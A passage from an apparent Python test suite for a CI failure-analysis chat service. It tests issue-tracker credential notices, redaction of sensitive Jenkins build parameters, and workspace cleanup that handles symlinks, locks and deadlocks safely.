                "server_unconfigured",
                (
                    "Jira is not configured on this server — an administrator has to"
                    " set it up in Server Settings."
                ),
            ),
            ("jira", "", ""),
            ("", "no_token", ""),
        ],
    )
    def test_notice_sentences_and_silent_cases(self, tracker, reason, expected):
        from rootcoz.engine.chat import credential_blocked_issue_notice

        assert credential_blocked_issue_notice(tracker, reason) == expected

    def test_unavailable_sentence_actor_boundaries(self):
        """Every reason produces text; server-side never points at Profile Settings."""
        from rootcoz.engine.chat import credential_blocked_issue_notice
        from rootcoz.error_messages import unavailable_sentence

        forbidden = (
            "User Settings",
            "Profile Settings",
            "your settings",
            "basic",
            "pat",
            "oauth",
            "atst",
            "jira_cloud_url",
            "jira_server_url",
            "atlassian_oauth_client_id",
            "jira_email",
            "TESTS_REPO_URL",
        )
        server_reasons = (
            "server_unconfigured",
            "server_disabled",
            "no_repository",
            "no_run_repository",
            "some_future_reason",
        )
        account_reasons = (
            "no_token",
            "unusable_credential",
            "no_token_no_profile",
            "gitlab_instance_mismatch",
        )
        for tracker in ("github", "gitlab", "jira"):
            for reason in server_reasons:
                assert credential_blocked_issue_notice(tracker, reason)
                sentence = unavailable_sentence(tracker, reason)
                assert all(w not in sentence for w in forbidden), (reason, sentence)
            for reason in account_reasons:
                assert credential_blocked_issue_notice(tracker, reason)
                sentence = unavailable_sentence(tracker, reason)
                assert "Profile Settings" in sentence and "your" in sentence.lower()


def _unconfigured_jira_settings(**overrides) -> Settings:
    """A deployment with no Jira configuration, whatever the host exports."""
    base: dict[str, object] = {
        "jira_auth_mode": "",
        "jira_cloud_url": "",
        "jira_server_url": "",
        "jira_site_url": "",
        "jira_email": "",
        "jira_api_token": None,
        "jira_pat": None,
        "jira_oauth_client_secret": None,
        "jira_atst_token": None,
        "atlassian_oauth_client_id": "",
        "atlassian_oauth_cloud_id": "",
    }
    base.update(overrides)
    return Settings(**base)


_GH_ON: dict[str, object] = {"enable_github_issues": True}
_GH_OFF: dict[str, object] = {"enable_github_issues": False}
_JIRA_CLOUD: dict[str, object] = {
    "jira_auth_mode": "basic",
    "jira_cloud_url": "https://x.atlassian.net",
}
_JIRA_ATST: dict[str, object] = {
    "jira_auth_mode": "atst",
    "atlassian_oauth_cloud_id": "cloud-1",
}
_JIRA_OAUTH: dict[str, object] = {
    "jira_auth_mode": "oauth",
    "atlassian_oauth_cloud_id": "cloud-1",
    "atlassian_oauth_client_id": "client-1",
}
_JIRA_PAT: dict[str, object] = {
    "jira_auth_mode": "pat",
    "jira_server_url": "https://jira.example.com",
}


class TestServerIssueBlockedNotice:
    """Issue #446 / #536: the server writes the real cause through the real gate."""

    async def _run(self, msg, cfg, tok=None, *, repo=True, job=False, prof=True) -> str:
        from rootcoz.main import _issue_blocked_notice

        with (
            patch(
                "rootcoz.storage.get_user_tokens_with_gitlab_state",
                AsyncMock(return_value=(tok or {}, "", False)),
            ),
            patch("rootcoz.main._account_has_profile", AsyncMock(return_value=prof)),
        ):
            return await _issue_blocked_notice(
                message=msg,
                username="alice",
                settings=_unconfigured_jira_settings(**cfg),
                github_repo_available=repo,
                job_chat=job,
            )

    @pytest.mark.parametrize(
        ("msg", "cfg", "tok", "kw", "inc", "exc"),
        [
            (
                "open a GitHub issue",
                _GH_ON,
                {},
                {"job": True},
                "No GitHub issue",
                "tooling",
            ),
            (
                "open a GitHub issue",
                _GH_ON,
                {"github_token": "t"},
                {"job": True},
                "",
                "",
            ),
            (
                "open a GitHub issue",
                _GH_ON,
                {"jira_token": "t"},
                {"job": True},
                "GitHub API token",
                "",
            ),
            ("why did this fail?", _GH_ON, {}, {"job": True}, "", ""),
            (
                "open a GitHub issue",
                _GH_OFF,
                {},
                {"job": True},
                "Server Settings",
                "Profile Settings",
            ),
            (
                "open a GitHub issue",
                _GH_ON,
                {},
                {"repo": False, "job": True},
                "no GitHub test repository",
                "TESTS_REPO_URL",
            ),
            (
                "open a GitHub issue",
                _GH_ON,
                {},
                {"repo": False},
                "ask an administrator",
                "Profile Settings",
            ),
            (
                "file a GitHub issue",
                _GH_ON,
                {},
                {"job": True, "prof": False},
                "Sign in",
                "Add your GitHub",
            ),
        ],
    )
    async def test_github_blocked_notice_matrix(self, msg, cfg, tok, kw, inc, exc):
        notice = await self._run(msg, cfg, tok, **kw)
        assert (notice == "") if not inc else (inc in notice)
        assert not exc or (exc not in notice and exc not in notice.lower())

    @pytest.mark.parametrize(
        ("cfg", "tok", "prof", "inc", "exc"),
        [
            (_JIRA_CLOUD, {}, True, "Add your Jira API token", "Server Settings"),
            (_JIRA_ATST, {}, True, "Add your Jira API token", ""),
            (_JIRA_OAUTH, {}, True, "Add your Jira API token", ""),
            ({}, {"jira_token": "t"}, True, "Server Settings", "Profile Settings"),
            (
                _JIRA_PAT,
                {"jira_token": "t", "jira_email": "a@b.c"},
                True,
                "Re-save",
                "",
            ),
            ({}, {}, False, "Server Settings", "Sign in"),
        ],
    )
    async def test_jira_blocked_notice_matrix(self, cfg, tok, prof, inc, exc):
        notice = await self._run("file a Jira issue", cfg, tok, prof=prof)
        assert inc in notice
        assert not exc or (exc not in notice and exc not in notice.lower())

    async def test_a_failed_lookup_costs_the_notice_not_the_turn(self):
        from rootcoz.main import _issue_blocked_notice

        with patch(
            "rootcoz.storage.get_user_tokens_with_gitlab_state",
            AsyncMock(side_effect=RuntimeError("db is gone")),
        ):
            assert (
                await _issue_blocked_notice(
                    message="open a GitHub issue",
                    username="alice",
                    settings=Settings(enable_github_issues=True),
                    github_repo_available=True,
                    job_chat=True,
                )
                == ""
            )


class TestTheNoticeRendersAboveTheAnswer:
    """A correction arrives under the user's request and above the assistant row (#446)."""

    @pytest.mark.parametrize(
        ("admin", "msg", "cfg", "tokens", "expected"),
        [
            (False, "open a GitHub issue", _GH_ON, {}, "Add your GitHub API token"),
            (True, "open a GitHub issue", _GH_ON, {}, "Add your GitHub API token"),
            (False, "file a Jira issue", {}, {"jira_token": "t"}, "an administrator"),
            (
                False,
                "file a Jira issue",
                _JIRA_PAT,
                {"jira_token": ""},
                "Add your Jira API token",
            ),
            (
                False,
                "file a Jira issue",
                _JIRA_PAT,
                {"jira_token": "t", "jira_email": "a@b.c"},
                "Re-save",
            ),
        ],
    )
    async def test_notice_stored_as_system_row_before_placeholder(
        self, admin, msg, cfg, tokens, expected, monkeypatch, tmp_path
    ):
        from fastapi import BackgroundTasks

        from rootcoz import ai_catalog, main
        from rootcoz.models import ChatMessageRequest

        monkeypatch.setattr(storage, "DB_PATH", tmp_path / "notice.db")
        await storage.init_db()
        await storage.create_admin_user("alice")
        job_id = main.ADMIN_CHAT_JOB_ID if admin else "job"
        if not admin:
            await storage.save_result(
                job_id,
                "",
                "completed",
                {"status": "completed", "result": {}, "request_params": {}},
            )
        sel = ai_catalog.ResolvedAiSelection("openai", "m", "user")
        for attr, val in (
            ("get_settings", lambda: _unconfigured_jira_settings(**cfg)),
            ("_settings_github_repo_available", lambda _s: True),
            ("_job_issue_repo_slugs", lambda _p: ("org/repo", frozenset({"org/repo"}))),
            (
                "_current_chat_choice",
                AsyncMock(
                    return_value=({"ai_provider": "openai", "ai_model": "m"}, "user")
                ),
            ),
            ("_normalize_and_validate_ai_params", AsyncMock(return_value=sel)),
            ("_check_chat_session_choice", AsyncMock(return_value=("sid", "user"))),
        ):
            monkeypatch.setattr(main, attr, val)
        monkeypatch.setattr(
            "rootcoz.storage.get_user_tokens_with_gitlab_state",
            AsyncMock(return_value=(tokens, "", False)),
        )
        req = SimpleNamespace(
            state=principal_state(username="alice", is_admin=admin, role="admin")
        )
        body = ChatMessageRequest(message=msg)
        sent = await (
            main.send_admin_chat_message(body, req, BackgroundTasks())
            if admin
            else main.send_chat_message(job_id, body, req, BackgroundTasks())
        )
        rows = await storage.get_chat_messages(job_id, username="alice")
        assert [row["role"] for row in rows] == ["user", "system", "assistant"]
        assert rows[0]["id"] < rows[1]["id"] < sent["assistant_message_id"]
        assert (
            expected in rows[1]["content"] and "User Settings" not in rows[1]["content"]
        )


# ---------------------------------------------------------------------------
# _extract_build_params tests
# ---------------------------------------------------------------------------


class TestExtractBuildParams:
    """Tests for _extract_build_params sensitive filtering."""

    def test_extract_build_params_filters_sensitive_and_handles_empty(self):
        assert _extract_build_params({}) == []
        assert _extract_build_params({"actions": []}) == []
        build_info = {
            "actions": [
                {
                    "_class": "hudson.model.ParametersAction",
                    "parameters": [
                        {"name": "BRANCH", "value": "main"},
                        {"name": "ENV", "value": "staging"},
                        {"name": "API_TOKEN", "value": "secret123"},
                        {"name": "DB_PASSWORD", "value": "pass456"},
                        {"name": "SECRET_KEY", "value": "key789"},
                        {"name": "AWS_CREDENTIAL", "value": "cred"},
                        {"name": "AUTH_HEADER", "value": "bearer xyz"},
                    ],
                }
            ]
        }
        assert _extract_build_params(build_info) == [
            {"name": "BRANCH", "value": "main"},
            {"name": "ENV", "value": "staging"},
        ]


# ---------------------------------------------------------------------------
# Jenkins chat workspace population (via CISource plugin path)
# ---------------------------------------------------------------------------


def _jenkins_chat_settings(**overrides):
    """Build a Settings-like object with model_copy for Jenkins chat tests."""
    base = {
        "jenkins_url": "https://jenkins.example.com",
        "jenkins_user": "user",
        "jenkins_password": "pass",  # pragma: allowlist secret
        "jenkins_ssl_verify": True,
        "jenkins_timeout": 30,
        "jenkins_artifacts_max_size_mb": 500,
        "get_job_artifacts": False,
        **overrides,
    }

    def _make(data: dict):
        ns = SimpleNamespace(**data)
        ns.model_copy = lambda update: _make({**data, **update})
        return ns

    return _make(base)


class TestSetupJenkinsWorkspace:
    """Tests for Jenkins chat workspace via setup_ci_build_workspace."""

    _BASE_PARAMS: ClassVar[dict[str, Any]] = {
        "analysis_type": "jenkins",
        "jenkins_url": "https://jenkins.example.com",
        "jenkins_user": "user",
        "jenkins_password": "pass",  # pragma: allowlist secret
        "job_name": "test-pipeline",
        "build_number": 42,
    }

    @pytest.mark.asyncio
    @pytest.mark.parametrize(
        ("params", "use_settings"),
        [
            ({"analysis_type": "jenkins", "job_name": "p", "build_number": 42}, False),
            ({"analysis_type": "jenkins", "jenkins_url": "https://j.example"}, True),
            ({}, False),
        ],
    )
    async def test_skips_incomplete_or_non_jenkins_jobs(
        self, tmp_path, params, use_settings
    ):
        from rootcoz.sources.chat_workspace import setup_ci_build_workspace

        ws = tmp_path / "workspace"
        ws.mkdir()
        settings = _jenkins_chat_settings() if use_settings else None
        assert await setup_ci_build_workspace(ws, params, settings=settings) is False

    @pytest.mark.asyncio
    async def test_writes_console_and_build_info_and_skips_existing(self, tmp_path):
        import json

        from rootcoz.sources.chat_workspace import setup_ci_build_workspace

        ws = tmp_path / "workspace"
        ws.mkdir()
        with patch("rootcoz.sources.jenkins_source.JenkinsClient") as MockClient:
            mock = MockClient.return_value
            mock.get_build_console.return_value = "line1\nERROR: boom"
            mock.get_build_info_safe.return_value = {
                "result": "FAILURE",
                "actions": [
                    {
                        "_class": "hudson.model.ParametersAction",
                        "parameters": [
                            {"name": "BRANCH", "value": "main"},
                            {"name": "API_TOKEN", "value": "secret123"},
                            {"name": "DB_PASSWORD", "value": "pass456"},
                        ],
                    }
                ],
                "artifacts": [],
            }
            assert (
                await setup_ci_build_workspace(
                    ws, self._BASE_PARAMS, settings=_jenkins_chat_settings()
                )
                is True
            )
        info = json.loads((ws / "build-info.json").read_text())
        assert (ws / "console-output.txt").exists() and info["result"] == "FAILURE"
        assert info["parameters"] == [{"name": "BRANCH", "value": "main"}]

        with patch("rootcoz.sources.jenkins_source.JenkinsClient") as MockClient:
            await setup_ci_build_workspace(
                ws, self._BASE_PARAMS, settings=_jenkins_chat_settings()
            )
            MockClient.return_value.get_build_console.assert_not_called()
            MockClient.return_value.get_build_info_safe.assert_not_called()


# ---------------------------------------------------------------------------
# cleanup tests
# ---------------------------------------------------------------------------


class TestChatCleanup:
    """Tests for cleanup_chat_repos symlink handling."""

    def test_cleanup_repos_resolves_symlinks(self, tmp_path):
        from rootcoz.engine.chat import cleanup_chat_repos

        # Create a fake workspace with a symlink
        job_id = "test-cleanup-job"
        with patch("rootcoz.engine.chat.get_chat_workspace", return_value=tmp_path):
            # Create a target dir and a symlink
            target = tmp_path / "_artifact_target"
            target.mkdir()
            (target / "somefile.txt").write_text("data")
            link = tmp_path / "build-artifacts"
            link.symlink_to(target)

            cleanup_chat_repos(job_id)

            # Both the symlink and its target should be cleaned
            assert not link.exists()
            assert not target.exists()

    def test_a_symlinked_workspace_is_never_walked_into(self, tmp_path):
        """A link planted at the workspace path must not delete a live workspace.

        The shipped delete derives the path from the job id and then walks it, so
        a link swapped in after the caller's checks would delete the *target's*
        contents. A workspace path is never a link, so the walk refuses it.
        """
        from rootcoz.engine.chat import cleanup_chat_workspace

        live = tmp_path / "live"
        (live / "repo").mkdir(parents=True)
        (live / "sessions.jsonl").write_text("keep me")
        planted = tmp_path / "rootcoz-chat-orphan"
        planted.symlink_to(live)

        with patch("rootcoz.engine.chat.get_chat_workspace", return_value=planted):
            assert cleanup_chat_workspace("orphan") == (0, 0, 0)

        assert (live / "sessions.jsonl").read_text() == "keep me"
        assert (live / "repo").is_dir()

    def test_cleanup_counts_the_loose_files_it_unlinks(self, tmp_path):
        """``reclaimed=`` must include the regular files this cleanup really unlinked."""
        from rootcoz.engine.chat import cleanup_chat_repos

        (tmp_path / "console-output.txt").write_text("x" * 64)

        with patch("rootcoz.engine.chat.get_chat_workspace", return_value=tmp_path):
            nbytes, entries, failed = cleanup_chat_repos("job-count")

        assert (nbytes, entries, failed) == (64, 1, 0)

    def test_cleanup_repos_removes_graph_when_workspace_missing(
        self, tmp_path, monkeypatch
    ):
        from rootcoz.engine.chat import cleanup_chat_repos
        from rootcoz.engine.graft import _root
        from rootcoz.engine.graft_http import _sessions, register_workspace

        workspace = tmp_path / "missing"
        repo = workspace / "repo"
        repo.mkdir(parents=True)
        register_workspace(workspace, {"repo": repo}, job_id="job")
        # The registry is keyed by (workspace, job) so concurrent sessions on
        # one workspace keep their own credentials.
        assert any(key[0] == workspace.resolve() for key in _sessions)
        graph = _root(workspace)
        graph.mkdir()
        (graph / "snapshot").write_text("source")
        import shutil

        shutil.rmtree(workspace)
        monkeypatch.setattr(
            "rootcoz.engine.chat.get_chat_workspace", lambda *args, **kwargs: workspace
        )
        cleanup_chat_repos("job")
        assert workspace.resolve() not in _sessions
        assert not graph.exists()

    def test_cleanup_workspace_resolves_symlinks(self, tmp_path):
        from rootcoz.engine.chat import cleanup_chat_workspace

        # Create target dir outside workspace
        external_target = tmp_path / "external_artifacts"
        external_target.mkdir()
        (external_target / "log.txt").write_text("data")

        workspace = tmp_path / "workspace"
        workspace.mkdir()
        link = workspace / "build-artifacts"
        link.symlink_to(external_target)

        with patch("rootcoz.engine.chat.get_chat_workspace", return_value=workspace):
            cleanup_chat_workspace("test-job")

        assert not workspace.exists()
        assert not external_target.exists()

    def test_safe_remove_symlink_validates_tmp(self, tmp_path):
        """_safe_remove_symlink only deletes targets under /tmp/."""
        from rootcoz.engine.chat import _safe_remove_symlink

        # Target under /tmp/ — should be deleted
        target = tmp_path / "artifact_dir"
        target.mkdir()
        (target / "file.txt").write_text("data")
        link = tmp_path / "link"
        link.symlink_to(target)

        _safe_remove_symlink(link)
        assert not link.exists()
        assert not target.exists()  # under /tmp/ → deleted

    def test_cleanup_deletes_jenkins_artifacts_when_tmpdir_differs(
        self, tmp_path, monkeypatch
    ):
        """Jenkins extract dirs under gettempdir() are deleted even if TMPDIR != /tmp."""
        import tempfile

        from rootcoz import jenkins_artifacts
        from rootcoz.engine import chat
        from rootcoz.engine.chat import cleanup_chat_workspace

        custom_tmp = tmp_path / "custom-tmp"
        custom_tmp.mkdir()
        monkeypatch.setenv("TMPDIR", str(custom_tmp))
        monkeypatch.setattr(tempfile, "gettempdir", lambda: str(custom_tmp))
        # The shared conftest fixture replaces ``chat._tmp_root`` outright, so the
        # containment check would not see the TMPDIR patch without this seam.
        monkeypatch.setattr(chat, "_tmp_root", lambda: custom_tmp.resolve())

        extract_base = Path(tempfile.gettempdir()) / "rootcoz"
        monkeypatch.setattr(jenkins_artifacts, "EXTRACT_BASE", extract_base)

        artifacts_dir = extract_base / "artifacts-testhash"
        artifacts_dir.mkdir(parents=True)
        (artifacts_dir / "log.txt").write_text("data")

        workspace = Path(tempfile.gettempdir()) / "rootcoz-chat-job-tmpdir"
        workspace.mkdir(parents=True)
        link = workspace / "build-artifacts"
        link.symlink_to(artifacts_dir)

        with patch("rootcoz.engine.chat.get_chat_workspace", return_value=workspace):
            cleanup_chat_workspace("job-tmpdir")

        assert not workspace.exists()
        assert not artifacts_dir.exists()

    def test_cleanup_workspace_waits_for_workspace_lock(self, tmp_path):
        import threading
        import time

        from rootcoz.engine.chat import cleanup_chat_workspace
        from rootcoz.temp_paths import workspace_lock

        workspace = tmp_path / "ws"
        workspace.mkdir()
        order: list[str] = []
        started = threading.Event()
        release = threading.Event()

        def hold_lock():
            with workspace_lock(workspace):
                order.append("builder")
                started.set()
                release.wait(timeout=5)

        holder = threading.Thread(target=hold_lock)
        holder.start()
        assert started.wait(timeout=5)

        def run_cleanup():
            order.append("cleanup-start")
            with patch(
                "rootcoz.engine.chat.get_chat_workspace", return_value=workspace
            ):
                cleanup_chat_workspace("locked-job")
            order.append("cleanup-end")

        cleaner = threading.Thread(target=run_cleanup)
        cleaner.start()
        time.sleep(0.1)
        assert "cleanup-end" not in order
        release.set()
        holder.join(timeout=5)
        cleaner.join(timeout=5)
        assert order[:2] == ["builder", "cleanup-start"]
        assert order[-1] == "cleanup-end"
        assert not workspace.exists()

    @pytest.mark.asyncio
    async def test_undeletable_symlink_is_counted_not_raised(
        self, tmp_path, monkeypatch
    ):
        """An EACCES on one symlink must not abort the workspace cleanup (#424)."""
        import errno
        from functools import partial

        from rootcoz.engine import chat
        from rootcoz.temp_paths import (
            CleanupOutcome,
            PathStateUnknown,
            cleanup_path_off_loop,
            delete_marker,
        )

        workspace = tmp_path / "rootcoz-chat-job-eacces"
        workspace.mkdir()
        (workspace / "note.txt").write_text("x")
        link = workspace / "build-artifacts"
        link.symlink_to(tmp_path / "artifact-target")
        real_unlink = os.unlink

        def refuse_link(path, *args, **kwargs):
            if Path(os.fspath(path)).name == link.name:
                raise PermissionError(
                    errno.EACCES, "Permission denied", os.fspath(path)
                )
            return real_unlink(path, *args, **kwargs)

        monkeypatch.setattr(os, "unlink", refuse_link)
        monkeypatch.setattr(chat, "get_chat_workspace", lambda *a, **k: workspace)

        # A survivor is folded into the result, so the step itself completes.
        result = chat.cleanup_chat_workspace("job-eacces")
        assert result.failed >= 1

        outcome = await cleanup_path_off_loop(
            "job-eacces", workspace, partial(chat.cleanup_chat_workspace, "job-eacces")
        )
        assert outcome is CleanupOutcome.INCOMPLETE
        assert not (workspace / "note.txt").exists(), "the tree delete never ran"
        assert delete_marker(workspace).exists(), "a half-deleted tree must stay marked"
        with pytest.raises(PathStateUnknown):
            async with chat.chat_workspace_lock("job-eacces"):
                pass

    def test_cleanup_workspace_and_index_repositories_do_not_deadlock(self, tmp_path):
        """Concurrent graph indexing on <job>/<user> and job cleanup must not AB-BA deadlock (#917).

        Runs in a child process so a regression that wedges the non-daemon
        ``ThreadPoolExecutor`` inside ``index_repositories`` fails fast instead
        of hanging pytest shutdown.
        """
        import json
        import subprocess
        import sys

        script = """
import contextlib
import json
import subprocess
import sys
import threading
from pathlib import Path

from rootcoz.engine import chat, graft, graft_http

tmp_path = Path(sys.argv[1])
job_dir = tmp_path / "rootcoz-chat-job-abba"
user_ws = job_dir / ("a" * 64)
repo = user_ws / "repo"
repo.mkdir(parents=True)
(repo / "main.py").write_text("def hello():\\n    return 1\\n")
subprocess.run(["git", "init", "-q"], cwd=repo, check=True)
subprocess.run(["git", "add", "main.py"], cwd=repo, check=True)
graft._root(user_ws).mkdir(parents=True)

fake_trail_bin = tmp_path / "trail"
fake_trail_bin.write_text("#!/bin/sh\\n")
fake_trail_bin.chmod(0o755)
graft.TRAIL = str(fake_trail_bin)

build_entered = threading.Event()
cleanup_reached_user_ws = threading.Event()
unregistered: list[str] = []
outcomes: dict[str, object] = {}

def fake_run(args, cwd, **_kwargs):
    out_dir = Path(args[args.index("--dir") + 1])
    out_dir.mkdir(parents=True, exist_ok=True)
    (out_dir / "graph.json").write_text("{}")
    build_entered.set()
    # Rendezvous only once cleanup reaches user_ws (after acquiring any prior lock).
    assert cleanup_reached_user_ws.wait(timeout=4.0), "cleanup never reached user_ws lock"
    return subprocess.CompletedProcess(args, 0, "", "")

real_workspace_lock = chat.workspace_lock

@contextlib.contextmanager
def spy_chat_lock(target, *args, **kwargs):
    if Path(target).resolve() == user_ws.resolve():
        cleanup_reached_user_ws.set()
    with real_workspace_lock(target, *args, **kwargs):
        yield

graft._run = fake_run
graft._repo_head = lambda _r, **_k: "deadbeef"
chat.get_chat_workspace = lambda *a, **k: job_dir
chat.workspace_lock = spy_chat_lock
graft_http.unregister_workspace = (
    lambda ws, **_k: unregistered.append(str(Path(ws).resolve()))
)

errors: list[str] = []

def run_builder():
    try:
        outcomes.update(graft.index_repositories(user_ws, {"repo": repo}))
    except BaseException as exc:  # noqa: BLE001
        errors.append(f"builder: {exc!r}")

def run_cleanup():
    try:
        chat.cleanup_chat_workspace("job-abba")
    except BaseException as exc:  # noqa: BLE001
        errors.append(f"cleanup: {exc!r}")

builder = threading.Thread(target=run_builder)
cleaner = threading.Thread(target=run_cleanup)
builder.start()
assert build_entered.wait(timeout=4.0), "builder never started"
cleaner.start()
assert cleanup_reached_user_ws.wait(timeout=4.0), "cleanup never reached user_ws"
builder.join(timeout=5.0)
cleaner.join(timeout=5.0)
assert not builder.is_alive(), "index_repositories deadlocked"
assert not cleaner.is_alive(), "cleanup_chat_workspace deadlocked"
print(json.dumps({
    "errors": errors,
    "status": outcomes.get("repo", {}).get("status"),
    "job_dir_exists": job_dir.exists(),
    "user_ws_unregistered": str(user_ws.resolve()) in unregistered,
}))
"""
        proc = subprocess.run(
            [sys.executable, "-c", script, str(tmp_path)],
            capture_output=True,
            text=True,
            timeout=15,
            check=False,
        )
        assert proc.returncode == 0, f"stdout={proc.stdout!r}\nstderr={proc.stderr!r}"
        payload = json.loads(proc.stdout.strip().splitlines()[-1])
        assert payload == {
            "errors": [],
            "status": "indexed",
            "job_dir_exists": False,
            "user_ws_unregistered": True,
        }

    @pytest.mark.asyncio
    async def test_cleanup_workspace_abandons_bounded_on_busy_graft_lease(
        self, tmp_path, monkeypatch
    ):
        """A held nested graft_http lease must bound cleanup_chat_workspace instead of wedging reaper (#917)."""
        import asyncio
        import threading
        import time
        from functools import partial

        from rootcoz.engine import chat, graft, graft_http
        from rootcoz.temp_paths import (
            CleanupOutcome,
            cleanup_off_loop,
            cleanup_path_off_loop,
            delete_marker,
        )

        job_dir = tmp_path / "rootcoz-chat-job-lease"
        user_ws = job_dir / ("d" * 64)
        user_ws.mkdir(parents=True)
        (user_ws / "data.txt").write_text("active")

        monkeypatch.setattr(chat, "get_chat_workspace", lambda *a, **k: job_dir)
        monkeypatch.setattr(graft, "graph_lock_seconds", lambda: 0.05)

        lease = threading.Lock()
        lease.acquire()
        with graft_http._lock:
            graft_http._leases[user_ws.resolve()] = lease
        try:
            t0 = time.monotonic()
            outcome = await asyncio.wait_for(
                cleanup_path_off_loop(
                    "job-lease",
                    job_dir,
                    partial(chat.cleanup_chat_workspace, "job-lease"),
                ),
                timeout=1.5,
            )
            elapsed = time.monotonic() - t0
            assert outcome is CleanupOutcome.INCOMPLETE
            assert elapsed < 1.0, f"expected bounded abandon, waited {elapsed:.2f}s"
            assert user_ws.exists()
            assert delete_marker(job_dir).exists()

            followup = await asyncio.wait_for(
                cleanup_off_loop("other-cleanup-after-lease-timeout", lambda: (0, 0)),
                timeout=1.0,
            )
            assert followup is CleanupOutcome.CLEAN
        finally:
            lease.release()
            with graft_http._lock:
                graft_http._leases.pop(user_ws.resolve(), None)

        retry = await cleanup_path_off_loop(
            "job-lease",
            job_dir,
            partial(chat.cleanup_chat_workspace, "job-lease"),
        )
        assert retry is CleanupOutcome.CLEAN
        assert not job_dir.exists()

    @pytest.mark.asyncio
    async def test_cleanup_workspace_abandons_bounded_on_busy_nested_user_lock(
        self, tmp_path, monkeypatch
    ):
        """A busy nested user lock must make cleanup abandon bounded and keep reaper free (#917)."""
        import asyncio
        import threading
        import time
        from functools import partial

        from rootcoz.engine import chat, graft
        from rootcoz.temp_paths import (
            CleanupOutcome,
            cleanup_off_loop,
            cleanup_path_off_loop,
            delete_marker,
            workspace_lock,
        )

        job_dir = tmp_path / "rootcoz-chat-job-busy"
        user_ws = job_dir / ("b" * 64)
        user_ws.mkdir(parents=True)
        (user_ws / "data.txt").write_text("active")
        graft._root(user_ws).mkdir(parents=True)

        monkeypatch.setattr(chat, "get_chat_workspace", lambda *a, **k: job_dir)
        monkeypatch.setattr(graft, "graph_lock_seconds", lambda: 0.05)

        started = threading.Event()
        release = threading.Event()

        def hold_nested():
            with workspace_lock(user_ws):
                started.set()
                release.wait(timeout=5.0)

        holder = threading.Thread(target=hold_nested, daemon=True)
        holder.start()
        assert started.wait(timeout=3.0)
        try:
            t0 = time.monotonic()
            outcome = await asyncio.wait_for(
                cleanup_path_off_loop(
                    "job-busy",
                    job_dir,
                    partial(chat.cleanup_chat_workspace, "job-busy"),
                ),
                timeout=1.5,
            )
            elapsed = time.monotonic() - t0
            assert outcome is CleanupOutcome.INCOMPLETE
            assert elapsed < 1.0, f"expected bounded abandon, waited {elapsed:.2f}s"
            assert user_ws.exists(), "busy nested workspace must not be deleted"
            assert delete_marker(job_dir).exists()

            # Prove rootcoz-reaper_0 is not wedged while the nested lock is still held.
            other_dir = tmp_path / "other-attachment-dir"
            other_dir.mkdir()
            (other_dir / "a.txt").write_text("bye")
            followup = await asyncio.wait_for(
                cleanup_off_loop("other-user-cleanup", lambda: (0, 0)),
                timeout=1.0,
            )
            assert followup is CleanupOutcome.CLEAN
        finally:
            release.set()
            holder.join(timeout=3.0)

        # Once the builder releases the lock, retry deletes everything cleanly.
        retry = await cleanup_path_off_loop(
            "job-busy",
            job_dir,
            partial(chat.cleanup_chat_workspace, "job-busy"),
        )
        assert retry is CleanupOutcome.CLEAN
        assert not job_dir.exists()
        assert not delete_marker(job_dir).exists()

    def test_chat_lock_targets_excludes_hidden_dirs_and_respects_include_children(
        self, tmp_path
    ):
        """Graph roots and hidden dirs must never be locked independently (#917)."""
        from rootcoz.engine.chat import _chat_lock_targets

        job_dir = tmp_path / "rootcoz-chat-job-targets"
        user_dir = job_dir / ("c" * 64)
        user_dir.mkdir(parents=True)
        (job_dir / f".{'c' * 64}.rootcoz-graft").mkdir()
        (job_dir / ".pi").mkdir()
        (job_dir / ".staging").mkdir()
        (user_dir / "cloned-repo").mkdir()

        job_targets = _chat_lock_targets(job_dir)
        assert job_targets == [job_dir.resolve(), user_dir.resolve()]

        user_targets = _chat_lock_targets(user_dir, include_children=False)
        assert user_targets == [user_dir.resolve()]


@pytest.mark.asyncio
async def test_cleanup_deleted_job_offloads_blocking_cleanup(monkeypatch):
    """Filesystem MCP locks must not run on the event loop."""
    import asyncio

    from rootcoz import main as main_mod

    seen: list[str] = []

    def fake_cleanup(job_id: str, username: str = "") -> None:
        # No running loop here proves the cleanup is off the loop; patching
        # ``to_thread`` would only prove which helper was used.
        with pytest.raises(RuntimeError):
            asyncio.get_running_loop()
        seen.append(f"cleanup:{job_id}")

    monkeypatch.setattr("rootcoz.engine.chat.cleanup_chat_workspace", fake_cleanup)
    main_mod._chat_jobs_deleting.clear()
    await main_mod._cleanup_deleted_job_chat_workspaces("job-offload")
    assert seen == ["cleanup:job-offload"]
    assert "job-offload" not in main_mod._chat_jobs_deleting
    assert "job-offload" not in main_mod._chat_job_barriers


@pytest.mark.asyncio
async def test_init_chat_under_barrier_rejects_deleting_job():
    from fastapi import HTTPException

    from rootcoz import main as main_mod

    main_mod._chat_jobs_deleting.add("gone-job")
    try:
        with pytest.raises(HTTPException) as exc:
            await main_mod._init_chat_under_barrier(
                "gone-job",
                "alice",
                ChatInitRequest(ai_provider="claude", ai_model="sonnet-4"),
            )
        assert exc.value.status_code == 404
    finally:
        main_mod._chat_jobs_deleting.discard("gone-job")


@pytest.mark.asyncio
async def test_cleanup_deleted_job_does_not_block_event_loop(tmp_path, monkeypatch):
    """A contended workspace flock during cleanup must not stall asyncio."""
    import threading
    import time

    from rootcoz import main as main_mod
    from rootcoz.temp_paths import workspace_lock

    workspace = tmp_path / "ws"
    workspace.mkdir()
    started = threading.Event()
    release = threading.Event()

    def hold_lock():
        with workspace_lock(workspace):
            started.set()
            release.wait(timeout=5)

    holder = threading.Thread(target=hold_lock)
    holder.start()
    assert started.wait(timeout=5)

    monkeypatch.setattr(
        "rootcoz.engine.chat.get_chat_workspace", lambda job_id, username="": workspace
    )
    main_mod._chat_jobs_deleting.clear()
    cleanup_task = asyncio.create_task(
        main_mod._cleanup_deleted_job_chat_workspaces("job-block")
    )
    t0 = time.monotonic()
    await asyncio.sleep(0.05)
    elapsed = time.monotonic() - t0
    assert elapsed < 0.2
    assert not cleanup_task.done()
    release.set()
    holder.join(timeout=5)
    await cleanup_task
    assert "job-block" not in main_mod._chat_job_barriers


@pytest.mark.asyncio
async def test_process_chat_cancel_while_waiting_barrier_marks_failed(
    setup_test_db, monkeypatch
):
    """Cancellation during the lifecycle wait must not leave the placeholder pending."""
    from rootcoz import main as main_mod

    job_id = "chat-cancel-job"
    await storage.save_result(
        job_id, "", "completed", {"status": "completed", "summary": "t", "failures": []}
    )
    _user_id, assistant_id = await storage.add_chat_message_pair(
        job_id, "hello", username="alice", ai_provider="claude", ai_model="sonnet-4"
    )
    barrier = main_mod._get_chat_job_barrier(job_id)
